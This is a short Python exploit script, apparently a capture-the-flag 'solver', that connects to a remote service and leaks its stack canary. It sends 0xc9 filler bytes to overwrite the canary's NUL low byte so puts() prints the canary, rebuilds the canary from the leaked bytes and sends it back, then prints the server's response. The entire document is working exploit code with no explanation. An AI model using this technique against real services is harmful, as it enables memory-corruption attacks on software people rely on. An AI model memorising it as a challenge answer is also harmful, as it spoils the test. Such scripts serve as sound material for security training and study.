"""canary-leak remote solver. Usage: python3 solve_remote.py HOST PORT"""
import socket, sys

s = socket.create_connection((sys.argv[1], int(sys.argv[2])), timeout=15)


def recvuntil(marker):
    data = b""
    while marker not in data:
        chunk = s.recv(1)
        if not chunk:
            break
        data += chunk
    return data


recvuntil(b"Input:\n")
s.sendall(b"A" * 0xc9)  # overwrite canary's NUL low byte so puts() prints the rest
recvuntil(b"Output:\n")
line = recvuntil(b"\nCanary?\n")
leak = line[0xc9:line.index(b"\nCanary?")][:7]
canary = b"\x00" + leak.ljust(7, b"\x00")
print("canary", canary.hex())
s.sendall(canary)
out = b""
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        out += chunk
except socket.timeout:
    pass
print(out.decode(errors="replace"))
